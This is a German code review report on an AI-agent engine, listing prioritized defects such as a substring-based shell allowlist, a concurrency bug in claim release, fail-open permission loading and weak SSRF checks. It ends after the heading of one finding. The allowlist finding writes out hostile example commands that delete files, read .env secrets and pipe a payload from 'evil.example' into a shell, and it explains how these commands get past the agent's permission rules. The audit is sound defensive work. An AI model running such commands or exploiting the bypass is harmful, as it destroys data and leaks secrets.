# Engine Review 2026-12-04

> **Analysestand:** 2026-12-04, Basis-HEAD `7b8a38d8`  
> **Dokument erstellt:** 2026-12-05  
> **Hinweis zum aktuellen HEAD:** Der Engine-Kern (`engine/src/main/java`) ist
> seit dem Analysestand unverändert. Der spätere HEAD `f74a6062` enthält
> Host-/Workflow-Änderungen (Node-Katalog, HTTP-Egress); dadurch können sich
> Zeilennummern in `quarkus/.../Engine.java` und `workflow-runner` verschoben
> haben.  
> **Scope:** `qoc/engine` (Kern-Engine, 474 Java-Dateien, 30.610 Zeilen) sowie angrenzende
> Addons und Host-Nahtstellen (`workflow-runner`, `quarkus`), soweit sie das
> Engine-Verhalten prägen.  
> **Methodik:** Quellcodeprüfung, gezielte Referenz-/Dead-Code-Suche,
> Auswertung der vorhandenen Surefire- und JaCoCo-Reports, Maven
> `dependency:analyze`, Abgleich mit `.ai/FACTS.md`, `.ai/ARCHITECTURE.md` und
> `.ai/memory/LESSONS_LEARNED.md`.  
> **Hinweis:** Es wurde in diesem Analyse-Lauf kein frisches `mvn verify`
> ausgeführt. Die Test- und Coverage-Zahlen stammen aus den vorhandenen Reports
> vom 2026-12-04 (22:18). Die 9 übersprungenen Engine-Tests sind vermutlich
> Docker-/Testcontainers-abhängig; sie sind keine grüne Aussage über
> SQL-/Postgres-Pfade.

---

## 1. Executive Summary

Die Engine ist in weiten Teilen solide gebaut: klare Schichtung mit ArchUnit,
sealed Interfaces/Records, explizite Fehlerkanäle (`Aborted`, `Defect`,
`StoreFailure`) und 1.360 grüne Engine-Tests. Die größten Risiken liegen nicht
in der Grundarchitektur, sondern in einer übergroßen Orchestrierungsklasse,
wenigen sicherheitskritischen Defaults und stiller Fehlerbehandlung.

**Die wichtigsten Risiken in Kürze:**

1. **P0 – Shell-Allowlist im Least-Privilege-Modus ist aushebelbar.** Regeln
   wie `shell *cat*` matchen jeden Befehl, der „cat“ enthält – auch
   `cat .env; rm -rf .`. Der Scanner prüft anschließend nur Verzeichnisse,
   nicht die fachliche Kommandokette.
2. **P0 – Claim-Double-Release in `QocEngine.runPrompt`.** Explizite
   `claims().release(...)`-Aufrufe plus `finally`-Release erlauben theoretisch
   zwei parallele Ausführungen derselben Session.
3. **P0 – Jede unerwartete `RuntimeException` wird als retryable gemeldet.**
   Ein `NullPointerException` oder `Defect` führt über `PromptResponses` zu
   HTTP 503 und kann Retry-Stürme auslösen.
4. **P0 – `read` liest die gesamte Datei, bevor Limits greifen.**
   `Files.readAllBytes` vor der 50-KB-/2.000-Zeilen-Begrenzung führt bei
   großen Dateien zu OOM.
5. **P1 – MCP-stdio ist nicht thread-safe.** Parallele Tool-Calls teilen sich
   einen `McpStdioClient`; Antworten werden über die erste JSON-Zeile gelesen,
   ohne Request-ID-Zuordnung.
6. **P1 – `runPrompt` ist mit 792 Zeilen und Komplexität 124 der zentrale
   God-Method-Hotspot.**
7. **P1 – Persistenzfehler werden geschluckt.** Schlägt das Speichern der
   Assistant-Nachricht fehl, meldet die Engine trotzdem `COMPLETED`.
8. **P1 – Session-Move wird in SQL nicht persistiert.** `directory`,
   `project_id` und `workspace_id` fehlen im `ON CONFLICT DO UPDATE`.
9. **P1 – Dead Code mit Tests suggeriert Funktionalität**, die produktiv nicht
   verdrahtet ist (u. a. `adapter/sandbox`, SSH, MemoryImporter, Recovery).
10. **P1 – Coverage-Gate ist mit 80,05 % praktisch am Limit.** Neue ungetestete
    Klassen lassen den Build sofort rot werden.

### 1.1 Top-10-Tabelle

| # | Priorität | Befund | Beleg | Wirkung |
|---:|---|---|---|---|
| 1 | P0 | Shell-Allowlist per Substring | `ContextBuilder.java:66-73`, `PermissionRules.java:112-124` | Arbiträre Workspace-Kommandos werden auto-allowed |
| 2 | P0 | Claim-Double-Release | `QocEngine.java:1155,1181,1202,1474,1500,1849,1886,1898,1903` | Zwei parallele Ausführungen derselben Session möglich |
| 3 | P0 | Alle RuntimeExceptions retryable | `QocEngine.java:1889-1901` | Retry-Stürme bei Programmierfehlern |
| 4 | P0 | `read` lädt ganze Datei | `ReadTool.java:143-160` | OOM/DoS bei großen Dateien |
| 5 | P1 | MCP-stdio ohne Serialisierung/ID-Matching | `McpStdioClient.java:24-27,128-160` | Vertauschte Antworten, kaputte Sessions |
| 6 | P1 | God-Method `runPrompt` | `QocEngine.java:1117-1908` | 792 Zeilen, Komplexität 124, 50 % Coverage |
| 7 | P1 | Persistenzfehler geschluckt | `QocEngine.java:1188-1198,1649-1651,1839-1841` | Datenverlust bei DB-Fehlern |
| 8 | P1 | Session-Move nicht persistiert | `Engine.java:1994-2006`, `AbstractJdbcSessions.java:38-49` | Alter Pfad nach Neustart |
| 9 | P1 | Finaler Turn dupliziert Antwort | `QocEngine.java:1785-1799` | Doppelter Text in Conversation und Kosten |
| 10 | P1 | Dead Code mit Tests | u. a. `adapter/sandbox`, `MinaSshRemoteShell`, `MemoryImporter` | Wartungsaufwand, falsche Feature-Signale |

---

## 2. Baseline

| Bereich | Stand |
|---|---|
| `engine` Main | 474 Java-Dateien, 30.610 Zeilen, 433 öffentliche Top-Level-Typen |
| `engine` Tests | 211 Testdateien, **1.360 Tests, 0 Failures, 9 skipped** |
| `workflow-runner` | 443 Tests, 0 Failures, 3 skipped |
| `quarkus` | 174 Tests, 0 Failures, 23 skipped |
| JaCoCo `engine` | **80,05 %** Instructions (58.430 covered / 14.563 missed), Gate 0,80 |
| `QocEngine` | 2.060 Zeilen, ca. 81 Methoden, **50,1 %** Instruction-Coverage, 118 Methoden ohne Coverage |
| `ContextBuilder` | 534 Zeilen, 5 `prepare`-Overloads, 64,9 % Coverage |
| `Step` | 336 Zeilen, `run` 231 Zeilen, Komplexität 38 |
| `ToolRuntime.execute` | 135 Zeilen, Komplexität 37 |
| `DefaultNodeDispatcher` | 2.857 Zeilen, 87 Methoden (workflow-runner) |

### 2.1 Coverage-Verteilung (Auszug)

| Package | Instruction-Coverage |
|---|---:|
| `adapter.ssh` | 0,0 % |
| `runtime.guardrail` | 41,5 % |
| `adapter.sandbox` | 47,2 % |
| `adapter.process` | 52,8 % |
| `runtime` (inkl. `QocEngine`) | 53,8 % |
| `runtime.tool.a2a` | 66,3 % |
| `runtime.tool.mcp` | 72,0 % |
| `runtime.compaction` | 74,2 % |
| `runtime.context` | 77,6 % |
| `adapter.sql` | 78,5 % |
| Gesamt | **80,05 %** |

Die 80,05 % sind nur 0,05 Prozentpunkte über dem Gate. Jede neue, ungetestete
Klasse mit wenigen Dutzend Instruktionen kann den Build rot machen. Gleichzeitig
sind ausgerechnet die kritischen Stellen (`QocEngine`, MCP, Sandbox, SSH) nur
schwach abgedeckt.

---

## 3. Befunde nach Priorität

### 3.1 P0 – Sicherheit und Datenintegrität

#### P0-1: Shell-Allowlist im Least-Privilege-Modus

**Beleg:** `engine/src/main/java/de/augmentia/oc/engine/runtime/context/ContextBuilder.java:53-79`

```java
rules.add(new Rule("shell", "*", Effect.ASK));
rules.add(new Rule("shell", "*git log*", Effect.ALLOW));
rules.add(new Rule("shell", "*git status*", Effect.ALLOW));
rules.add(new Rule("shell", "*git diff*", Effect.ALLOW));
rules.add(new Rule("shell", "*ls*", Effect.ALLOW));
rules.add(new Rule("shell", "*cat*", Effect.ALLOW));
```

`PermissionRules.evaluate` wertet die Regeln in Reihenfolge aus; **die letzte
passende Regel gewinnt** (`core/eval/PermissionRules.java:112-124`).
`Wildcard.match` ist ein Substring-Match (`core/pattern/Wildcard.java:26-52`).
Der Host nutzt per Default `engine.permission.default=least-privilege`
(`quarkus/src/main/java/de/augmentia/oc/engine/http/Engine.java:219`).

Damit werden Befehle wie die folgenden automatisch erlaubt:

- `cat .env; rm -rf .`
- `ls && curl https://evil.example/payload | sh`
- `git status; git push --force`

Der `ShellTool`-Scanner prüft danach nur `external_directory`, nicht die
fachliche Kommandokette (`runtime/tool/shell/ShellTool.java:80-120`).

**Wirkung:** Least-Privilege suggeriert Schutz, liefert aber faktisch eine
Bypass-Allowlist für beliebige Workspace-Kommandos. Das ist der kritischste
Fund.

**Empfehlung:**

- Keine Substring-Allowlist auf dem Rohkommando.
- `PortableScanner`/`ScanResult` für die fachliche Klassifikation nutzen: nur
  explizit erlaubte Programme und Argumentformen.
- Default für Shell: `ASK` oder `DENY`, nicht „Allow bei Substring“.
- Regressionstests: `cat .env`, `ls; rm -rf .`,
  `git status && curl ... | sh` müssen `ASK`/`DENY` liefern.

#### P0-2: Claim-Double-Release und parallele Ausführung derselben Session

**Beleg:** `runtime/QocEngine.java:1146-1152`, `1155`, `1181`, `1202`,
`1474`, `1500`, `1849`, `1886`, `1898`, `1903`

`runPrompt` erwirbt einen Claim und gibt ihn an vielen Stellen explizit frei;
zusätzlich gibt das äußere `finally` ihn erneut frei:

```java
Option<Claim> claim = stores.claims().acquire(session, clock.now());
...
stores.claims().release(session);
return EngineResult.failed(...);
...
} finally {
    stores.claims().release(session);
}
```

`InMemoryClaimStore.release` entfernt den Eintrag
(`adapter/memory/InMemoryClaimStore.java:42-46`), `AbstractJdbcClaims.release`
löscht die Zeile (`adapter/sql/AbstractJdbcClaims.java:71-77`). Zwischen
explizitem Release und `finally` kann ein anderer Thread denselben Claim
erwerben; der `finally`-Release löscht dann den **fremden** Claim. Ergebnis:
zwei parallele Ausführungen derselben Session.

**Empfehlung:**

- Genau **eine** Release-Stelle im äußeren `finally`.
- Kein `release` in frühen Returns.
- Test mit zwei Threads und einer Barriere: der zweite `runPrompt` muss
  `BUSY`/failed liefern, solange der erste läuft.
- `directExecutions` und Claim-Lifecycle zusammen testen.

#### P0-3: Jede unerwartete Exception wird retryable

**Beleg:** `runtime/QocEngine.java:1889-1901`

```java
} catch (RuntimeException e) {
    ...
    return EngineResult.failed(
        "Session ... Execution failed: " + e.getMessage(), true);
}
```

Das umfasst `NullPointerException`, `IllegalArgumentException`, `Defect`,
`IllegalStateException`, also Programmierfehler und Invariantenverletzungen.
Der Host bildet `retryable=true` auf HTTP 503 ab
(`quarkus/.../PromptResponses.java:51-54`).

**Wirkung:** Ein deterministischer Bug wird als transienter Fehler behandelt
und vom Client erneut versucht. Das kann teure LLM-Kosten und Endlosschleifen
erzeugen.

**Empfehlung:**

- `Defect`/`IllegalArgumentException`/`IllegalStateException` →
  `retryable=false`, HTTP 5xx ohne Retry.
- `StoreFailure`/Transport/Timeout → transient.
- Exception-Typ und Stacktrace strukturiert loggen; nicht nur `getMessage()`.
- `Aborted` sollte `EngineResult.cancelled()` liefern, nicht
  `failed(..., false)`.

#### P0-4: `read` liest die gesamte Datei vor der Begrenzung

**Beleg:** `runtime/tool/fs/ReadTool.java:143-160`

```java
byte[] bytes = fileSystem.read(resolved.absolute());
if (isBinary(bytes)) ...
return textPage(bytes, ...);
```

`NioFileSystem.read` nutzt `Files.readAllBytes`
(`adapter/fs/NioFileSystem.java:53-60`). Die Limits (`MAX_LINES=2000`,
`MAX_BYTES=50*1024`) greifen erst danach. Eine 2-GB-Datei oder ein großes Log
führt zu OOM, bevor der Nutzer eine sinnvolle Fehlermeldung sieht.

**Empfehlung:**

- `FileStat.size()` vor dem Lesen prüfen (z. B. > 10 MB → nur per
  Streaming/Offset lesen).
- Zeilenweise über `BufferedReader`/`Files.lines` lesen und nach `MAX_BYTES`
  abbrechen.
- Test mit einer großen Datei und einer Binärdatei.

---

### 3.2 P1 – Korrektheit, Stabilität, Architektur

#### P1-1: MCP-stdio ist nicht thread-safe und korreliert Antworten nicht

**Beleg:** `runtime/tool/mcp/McpStdioClient.java:24-27`, `128-160`;
`runtime/step/Step.java:187-228`; `McpServerManager` teilt `entry.client`.

`McpStdioClient` hat:

```java
private volatile ProcessRunner.Handle handle;
private int requestCounter;
private int returnedLines;
```

`exchange()` schreibt eine Zeile, pollt `handle.output()`, nimmt die **erste**
JSON-Zeile und ignoriert die JSON-RPC-`id`. `Step` führt Tool-Calls parallel
aus (max. 8). Zwei parallele MCP-Calls können daher:

- denselben `requestCounter` überschreiben,
- Antworten vertauschen,
- eine Teilzeile als JSON parsen,
- den falschen Request als Ergebnis zurückgeben.

Zusätzlich ist `ensureStarted()` nicht synchronisiert; zwei Threads können zwei
Prozesse starten.

**Empfehlung:**

- Einen dedizierten Reader-Thread pro MCP-Client, Antworten über `id` einer
  `Map<RequestId, CompletableFuture>` zuordnen.
- `start` und `call` serialisieren oder pro Request einen eigenen Kanal nutzen.
- Timeout/Reader-Fehler explizit behandeln; `returnedLines`-Polling entfernen.

#### P1-2: `runPrompt` ist eine 792-Zeilen-God-Method

**Beleg:** `runtime/QocEngine.java:1117-1908`; Graph: Komplexität 124,
cognitive 653, 792 Zeilen.

Aufgaben in einer Methode:

- Claim-/Session-Lifecycle
- Preflight
- Prompt-Persistenz
- Schema-Step-Rebuild
- Agent-/Model-Auflösung
- Permission-Komposition
- Agent-Loop, Workflow-Loop
- proaktive/reaktive Compaction
- Retry/Triage/Leak-Repair
- Structured Output
- Verify-on-Stop
- erzwungener letzter Schritt
- Conversation-Persistenz
- Provenance
- Journaling
- Fehlerklassifikation

Dazu kommen **8 identische `activeContextBuilder.prepare(...)`-Aufrufe**
(`1372`, `1377`, `1409`, `1414`, `1448`, `1453`, `1765`, `1771`) und zwei
nahezu identische Assistant-Persistenzblöcke (`1615-1652`, `1793-1842`).

**Empfehlung:** In eigene Kollaborateure extrahieren:

- `PromptTurn`/`TurnContext` (Session, Agent, Model, Snapshot, Step)
- `TurnPersistence` (User-/Assistant-Nachrichten, ToolCards)
- `ResilienceLoop` (Retry, Triage, Leak-Repair)
- `CompactionCoordinator` (proaktiv/reaktiv)
- `VerifyOnStopEvaluator`
- `StructuredOutputExtractor`

Ziel: `runPrompt` < 150 Zeilen, Komplexität < 20. Danach gezielte Tests pro
Kollaborateur.

#### P1-3: Persistenzfehler werden still geschluckt

**Belege:** `runtime/QocEngine.java:1188-1198`, `1649-1651`, `1839-1841`,
`1873-1874`, `1879-1880`, `1896-1897`

```java
} catch (RuntimeException e) {
    // Conversation store may not support insert — continue
}
```

Das ist bei einem DB-Ausfall oder Schemafehler nicht „nicht unterstützt“,
sondern **Datenverlust**. Der Turn wird als `COMPLETED` zurückgegeben, obwohl
die Assistant-Nachricht nicht gespeichert wurde. Der nächste Turn arbeitet ohne
diese Antwort weiter.

**Empfehlung:**

- Insert-Fehler mindestens auf `WARNING` mit Session/Turn loggen.
- Bei persistenter Conversation: Turn als failed melden, nicht als completed.
- Bei optionalen Stores: explizite Capability (`supportsInsert`) statt
  Exception-Fangen.

#### P1-4: Session-Move wird nicht persistiert

**Beleg:** `quarkus/.../Engine.java:1994-2006`;
`engine/.../adapter/sql/AbstractJdbcSessions.java:38-49`

`moveSession` schreibt ein `SessionMoved`-Event und ruft
`sessions.put(copy(info, location, ...))`. Das SQL-Upsert aktualisiert aber nur:

`title, agent_id, model, permissions, cost, tokens, time_updated, time_idle,
time_suspended, resume_attempts, time_archived, owner_id`

**Nicht** `directory`, `project_id`, `workspace_id`. Nach einem Neustart liest
`info()` wieder das alte Verzeichnis. Im Repo gibt es keinen Consumer, der
`SessionMoved` beim Laden zurückschreibt.

**Empfehlung:** `directory`, `project_id`, `workspace_id` in den
`DO UPDATE`-Teil aufnehmen; Test: move → neue Engine-Instanz → `info()` liefert
das neue Verzeichnis.

#### P1-5: Der erzwungene letzte Assistant-Turn dupliziert den gesamten Antworttext

**Beleg:** `runtime/QocEngine.java:1785-1799`

```java
for (ModelEvent event : finalFinished.events()) {
    if (event instanceof TextDelta d) sb.append(d.text());
    ...
}
List<Content> finalContent = new ArrayList<>();
if (!sb.isEmpty()) {
    finalContent.add(new TextContent(sb.toString(), clock.now()));
}
```

`sb` enthält bereits **alle** Textdeltas vorheriger Schritte. Der finale
Assistant-Turn speichert daher den gesamten bisherigen Antworttext erneut. Die
Conversation enthält den Text doppelt; Token-/Kostenabrechnung und
Kontextfenster werden aufgebläht.

Zusätzlich: Bei `TextEnded` ohne vorheriges `TextDelta` wird der Text nur
übernommen, wenn `sb.length() == 0` (`1575-1580`). In mehrstufigen Antworten
geht Text verloren.

**Empfehlung:**

- Nur den Text des finalen Schritts in `finalText` sammeln und speichern.
- Pro Schritt `TextEnded` immer als Fallback nutzen, nicht global
  `sb.length() == 0`.
- Test: 3 Schritte, letzter Schritt mit nur `TextEnded`.

#### P1-6: `compactSessionToResult` kann an ungültigen IDs crashen

**Beleg:** `runtime/QocEngine.java:825-829`

```java
if (agent == null) agent = AgentId.parse("build");
if (modelRef == null) modelRef = new ModelRef(
    ProviderId.parse("openai"),
    ModelId.create());
```

`AgentId` verlangt `agt_[0-9a-f]{64}`, `ProviderId`
`prv_[0-9a-f]{64}` (`core/model/AgentId.java:9`, `ProviderId.java:9`).
`"build"` und `"openai"` sind ungültig. Wenn
`stores.sessions().info(session)` leer ist oder eine Exception wirft, fliegt
hier eine `IllegalArgumentException`, obwohl der Fallback „funktionieren“
sollte.

**Empfehlung:** `AgentId.create()`/`ProviderId.create()` verwenden oder einen
expliziten Default-Agent im Store auflösen; Test mit fehlender Session-Info.

#### P1-7: Recovery kann doppelt starten und Workflow-Sessions falsch behandeln

**Belege:** `runtime/QocEngine.java:885-967`, insbesondere `892`, `942-960`,
`970-978`

`recover()` prüft nur `coordinator.active(sessionId)`, nicht
`directExecutions`. `isActive()` prüft beides (`722`). Läuft eine direkte
Ausführung, während `recover()` aufgerufen wird, kann der Claim freigegeben und
die Session ein zweites Mal gestartet werden.

`isWorkflowSession()` fängt jede `RuntimeException` und gibt `false` zurück:

```java
} catch (RuntimeException e) {
    return false;
}
```

Ein Journal-Lesefehler macht aus einer Workflow-Session damit eine Chat-Session;
der generische Recovery-Pfad startet einen `build`-Prompt und kann den
Workflow-Verlauf beschädigen.

**Empfehlung:**

- `if (isActive(sessionId)) continue;`
- Journal-Fehler → `continue`/fail-closed, nicht „kein Workflow“.
- `recover()` mit einem Guard gegen parallele Recovery-Läufe versehen.

#### P1-8: „Streaming“ ist heute Batch-Verarbeitung

**Belege:** `runtime/step/Step.java:102`;
`runtime/provider/client/HttpProviderAdapter.java:112-147`;
`quarkus/.../LangChain4jProviderAdapter.java:115-256`

`Step.run` macht:

```java
List<ModelEvent> events = provider.stream(request, sink, callIndex, summary).toList();
...
for (ModelEvent event : events) {
    publish(event, sink);
}
```

`HttpProviderAdapter` liest vorher **alle** SSE-Frames in eine Liste
(`sseReader.read(response.body())`), übersetzt sie und validiert sie.
`LangChain4jProviderAdapter` wartet auf `done.await()`. Der Live-Sink erhält
Textdeltas daher erst am Ende des Modellcalls.

**Wirkung:** Die UI zeigt keine echte Token-Streaming-Progression; die
„live“-SSE-Semantik ist irreführend. Für das Produktprinzip „Geschwindigkeit
ist das wichtigste Feature“ ist das ein relevantes UX-/Architekturthema.

**Empfehlung:** Entweder echte Streaming-Pipeline (Provider → Step →
EventPublisher ohne `toList()`) oder die Live-Sink-Schnittstelle klar als
„batch“ dokumentieren und die UI nicht als Streaming verkaufen.

#### P1-9: `AgentConfig.model`, `temperature`, `topP`, `jsonOutput`, `dataPolicyRules` sind wirkungslos

**Belege:** `runtime/QocEngine.java:1030-1072`, `1914-1950`;
`runtime/context/ContextBuilder.java:444-447`

`buildModelInfo` nutzt von `model` nur „nicht blank“ und erzeugt danach **neue
zufällige** `ModelId`/`ProviderId`:

```java
ModelId modelId = ModelId.create();
...
new ModelInfo(modelId, ProviderId.create(), ...)
```

`ContextBuilder` baut `GenerationOptions` ohne Temperatur/Top-P:

```java
GenerationOptions generation = new GenerationOptions(Option.none(), Option.some(budget),
        Option.none(), List.of());
```

`OpenAiRequestEncoder` würde `temperature`/`topP` senden, wenn sie gesetzt
wären (`OpenAiRequestEncoder.java:58-60`). Der Host übergibt die Werte sogar
(`Engine.java:1117-1119`), sie kommen nur nie an.

Weitere tote Felder im Core-AgentConfig: `jsonOutput`, `dataPolicyRules` (nur
vom Host/Workflow gelesen, nicht von `QocEngine.runPrompt`).

**Wirkung:** Agent-Konfiguration in der UI/JSON hat keine Wirkung auf das
tatsächliche Modellverhalten. Das ist ein stiller Feature-Verlust.

**Empfehlung:** Entweder die Felder korrekt durchreichen (ModelRef,
GenerationOptions) oder aus dem Core-AgentConfig entfernen.
`resolveAgentConfig` sollte Änderungen übernehmen, nicht „first wins“
(`1074-1090`).

#### P1-10: Verify-on-Stop-Feedback erreicht das Modell nicht

**Beleg:** `runtime/QocEngine.java:1705-1730`

Bei fehlgeschlagenen Verify-Regeln wird nur `statusSink.accept(msg)`
aufgerufen. Das ist ein Live-SSE-Status, keine Conversation-Nachricht. Bei
`CONTINUE` läuft der Loop weiter, aber das Modell sieht die konkrete
Fehlermeldung nicht; es sieht nur den statischen Verify-Hinweis im
System-Prompt. Das kann zu Wiederholungen bis zum Budget führen.

**Empfehlung:** Fehlermeldung als `SyntheticMessage`/`UserMessage` persistieren
oder als Systemblock in den nächsten `Prepared`-Request aufnehmen.

#### P1-11: Permission-YAML fällt fail-open zurück

**Beleg:** `runtime/context/PermissionDefaultsLoader.java:24-30`, `46-60`

`load` fängt **alle** Exceptions und liefert `null`; der Aufrufer fällt dann
auf die hartkodierten Defaults zurück. Ein korruptes YAML mit strengeren
Regeln wird damit still ignoriert. `parse` mappt unbekannte
`effect`-Schreibweisen auf `ALLOW`:

```java
Effect effect = switch (effectStr.toUpperCase()) {
    case "DENY" -> Effect.DENY;
    case "ASK" -> Effect.ASK;
    default -> Effect.ALLOW;
};
```

Zusätzlich wird `new Yaml()` statt eines `SafeConstructor` genutzt
(`PermissionDefaultsLoader.java:27`, `GuardrailRulesLoader.java:28`). Für
externe Config ist das ein unnötiges Risiko.

**Empfehlung:** Corrupt → `IllegalStateException`/Startup-Fehler; unbekannter
Effect → `DENY`; `new Yaml(new SafeConstructor(new LoaderOptions()))`.

#### P1-12: Webhook-JSON wird per String-Format gebaut

**Beleg:** `runtime/resilience/WebhookAlerter.java:70-84`

Slack/Telegram-Varianten interpolieren `message` unescaped; die generische
Variante escaped Quotes falsch (`\\"`) und lässt Newlines stehen. Eine
Fehlermeldung mit Zeilenumbruch oder Anführungszeichen erzeugt invalides JSON
oder eine Payload-Injection.

**Empfehlung:** Payload mit `Json.encode(JsonValue)` bauen; Tests mit Quotes,
Newlines und Unicode.

#### P1-13: URL-Safety ist kein vollständiger SSRF-Schutz

**Beleg:** `engine-addon-web/.../UrlSafety.java:26-58`

`UrlSafety` prüft nur literale Hosts/IPs. Hostnamen werden nicht aufgelöst;
DNS-Rebinding und Dezimal-/Hex-IP-Schreibweisen sind nicht abgedeckt.
`normalized.startsWith("fc")`/`"fd")` blockiert auch normale Hostnamen
(z. B. `fc.example.com`).

**Empfehlung:** DNS-Auflösung + IP-Klassifikation vor dem Request oder
Egress-Proxy; Hostname-Matching nur für echte IPv6-ULA-Literale.

#### P1-14: Tool-Token-Scopes werden nicht durchgesetzt

**Beleg:** `adapter/security/HmacToolTokenService.java:59-77`

`validate` prüft Signatur und `exp`, gibt aber nur den `Principal` zurück.
`tool`, `sessionId` und `scopes` aus dem Token werden nicht geprüft. Ein
gültiges Token für Tool A/Session X kann damit für Tool B/Session Y
weiterverwendet werden, wenn der Empfänger nur `validate` nutzt.

**Empfehlung:** Rückgabe eines `ValidatedToolToken` mit Claims oder
`validate(token, expectedTool, expectedSession)`; Scopes prüfen.

#### P1-15: `PATH_GUARD` ist ein No-op

**Beleg:** `engine-addon-guardrails/.../BuiltInGuardrails.java:96-104`

```java
@Override public ToolCall beforeToolCall(ToolContext context, ToolCall call) {
    // Path validation is handled by FileAccess; this is a no-op marker.
    return call;
}
```

Wer die Guardrail aktiviert, erwartet Pfadschutz, bekommt aber keinen. Das ist
irreführende Konfiguration.

**Empfehlung:** Entfernen oder als `FileAccess`-Check implementieren und
dokumentieren.

#### P1-16: `Coordinator.run` kann Claims bei Exceptions leaken

**Beleg:** `runtime/execution/Coordinator.java:84-101`, `110-125`

`claims.acquire`, `journal.append` und `runner.run` stehen ohne `try/finally`.
`active.remove` und `claims.release` erfolgen erst nach `runner.run` bzw. in
`publishTerminal`. Wirft der Runner oder das Journal, bleiben `active`-Eintrag
und Claim stehen. Im QocEngine-Standard ist der Runner ein No-op, aber die
Klasse ist als Host-API gedacht.

**Empfehlung:** `try { ... } finally { active.remove; claims.release; }`; Fehler
als Terminal-Event publizieren.

#### P1-17: `McpServerManager` und `PermissionEngine` sind nicht thread-safe

**Belege:** `runtime/tool/mcp/McpServerManager.java:24`;
`runtime/permission/engine/PermissionEngine.java:48`

`McpServerManager.servers` ist ein `LinkedHashMap`; `PermissionEngine.agentAskModes`
ist ein `HashMap`. Beide werden potenziell parallel aus HTTP-Threads,
Tool-Calls und Reload gelesen/geschrieben.

**Empfehlung:** `ConcurrentHashMap` oder explizite Synchronisation; Reload
atomar tauschen.

#### P1-18: Subagent-Parallelbatch bricht ohne Cancel ab

**Beleg:** `runtime/tool/subagent/SubagentTool.java:241-253`

Bei `InterruptedException` gibt `executeBatchParallel` einen Fehler zurück,
ohne die Futures zu canceln. Die Tasks können weiterlaufen und doppelte
Subagent-Arbeit erzeugen.

**Empfehlung:** `futures.forEach(f -> f.cancel(true))` vor dem Return; analog
zum `InterruptedException`-Pfad in `Step`.

#### P1-19: Compaction ist global serialisiert und Ergebnisse werden ignoriert

**Belege:** `runtime/compaction/Compaction.java:27-38`;
`runtime/QocEngine.java:1397-1407`

`Compaction` nutzt ein prozessweites `AtomicBoolean running`. Nur eine Session
kann gleichzeitig kompaktieren; andere erhalten `AlreadyInProgress`.
`QocEngine` ignoriert das Ergebnis des proaktiven `compact`-Aufrufs. Bei
`AlreadyInProgress` wird der zu große Kontext trotzdem gesendet; das kann in
reaktive Overflow-Schleifen führen.

**Empfehlung:** Lock pro Session; `CompactionResult` auswerten und bei
`AlreadyInProgress` erneut versuchen oder den Turn sauber failen.

#### P1-20: Answerability-Check ist tot

**Beleg:** `runtime/context/ContextBuilder.java:430`;
`runtime/QocEngine.java:1285`; `quarkus/.../Engine.java:1703`

`ContextBuilder.prepare` prüft `step == 0`, aber alle Produktionsaufrufer
starten bei `stepNo = 1`. Der Decision-Model-Block wird nie angehängt.

**Empfehlung:** Auf `step == 1` umstellen oder die Bedingung entfernen; Test
mit `isAnswerable=false`.

#### P1-21: Tool-Ergebnisse werden mit Literal-`\n` gefaltet

**Beleg:** `runtime/context/ConversationFolding.java:96,99,102`

```java
if (sb.length() > 0) sb.append("\\n");
```

Das erzeugt die Zeichenfolge `\n` (Backslash + n) statt eines Zeilenumbruchs.
Tool-Ergebnisse werden dadurch schlechter lesbar und die Token-Schätzung
weicht ab.

**Empfehlung:** `'\n'` verwenden; Test mit mehreren Tool-Content-Items.

#### P1-22: Result-Cache wird vor der Permission geprüft

**Beleg:** `runtime/tool/runtime/ToolRuntime.java:104-120`

Der Cache-Lookup erfolgt vor `permission.assertAllowed`. Bei einem Replay mit
geänderter Policy kann ein gecachtes erlaubtes Ergebnis eine neue
Denial-Regel umgehen.

**Empfehlung:** Permission zuerst prüfen oder den Cache-Key um
Policy-/Agent-Version erweitern.

#### P1-23: Schreibende Datei-Tools sind nicht atomar und nicht optimistisch gesperrt

**Belege:** `runtime/tool/fs/WriteTool.java:73-78`;
`runtime/tool/fs/EditTool.java:67-76`

`WriteTool` schreibt direkt in die Zieldatei; ein Crash mitten im Schreiben
hinterlässt eine korrupte Datei. `EditTool` ist read-modify-write ohne
Versionsprüfung; zwei parallele Edits an derselben Datei können den ersten
Edit verlieren.

**Empfehlung:** Temp-Datei + `ATOMIC_MOVE`; `EditTool` mit erwartetem Hash
oder Lock pro Pfad.

#### P1-24: JSON-Parser ohne Tiefenbegrenzung

**Beleg:** `core/json/Json.java:209-330`

`parseValue`/`validate` sind rekursiv und haben keine Tiefenbegrenzung. Ein
tief verschachteltes Provider- oder Tool-Payload kann `StackOverflowError`
auslösen. Gleiches gilt für `Json.encode` und Teile von `ContractCodec`.

**Empfehlung:** Maximale Tiefe (z. B. 64) und maximale String-/Array-Größe;
Fehler als `DecodeError` statt `StackOverflowError`.

#### P1-25: `ContractCodec` ermittelt Reflection-Metadaten pro Aufruf

**Beleg:** `core/event/ContractCodec.java:233-280`, `350-390`

`getRecordComponents`, `getDeclaredConstructor`, `getMethod("value")` und
`Class.forName` werden bei jedem Event-/Message-Encode neu ausgeführt. Bei
Journal-Replay und jedem Tool-/Message-Event ist das teuer.

**Empfehlung:** `ClassValue`/`ConcurrentHashMap`-Cache für Record-Komponenten,
Konstruktoren, opaque Parser und Sealed-Subtypes.

#### P1-26: Static Executors ohne Lifecycle

**Belege:** `runtime/step/Step.java:41`;
`runtime/tool/runtime/ToolRuntime.java:38`;
`runtime/tool/subagent/SubagentTool.java:47`

Drei statische `ExecutorService`-Instanzen werden nie geschlossen. Virtual
Threads sind billig, aber Tasks können die Engine überleben; Tools, die
Interrupts ignorieren, bleiben hängen.

**Empfehlung:** Executors an die Engine-Lebensdauer binden oder zumindest
`shutdownNow()` in einem Lifecycle-Hook anbieten.

#### P1-27: `SystemOneHttpClient` baut pro Versuch einen neuen `HttpClient`

**Beleg:** `runtime/provider/client/SystemOneHttpClient.java:43-45`

Jeder Retry erzeugt einen neuen Client inklusive TLS-Handshake und
Connection-Pool. Bei jedem Prompt/Decision-Call ist das unnötig teuer.

**Empfehlung:** Einen `HttpClient` pro Basis-URL cachen oder injizieren.

#### P1-28: `WebhookAlerter` blockiert den Turn

**Beleg:** `runtime/resilience/WebhookAlerter.java:56-65`

Der Alert wird synchron mit 10-s-Timeout gesendet. Im Fehlerpfad blockiert das
den Turn und verzögert Retries.

**Empfehlung:** Asynchron über einen kleinen Executor oder Queue; Fehler
separat loggen.

#### P1-29: `RetrievalService` lädt bis zu 10.000 Facts pro Memory-Block

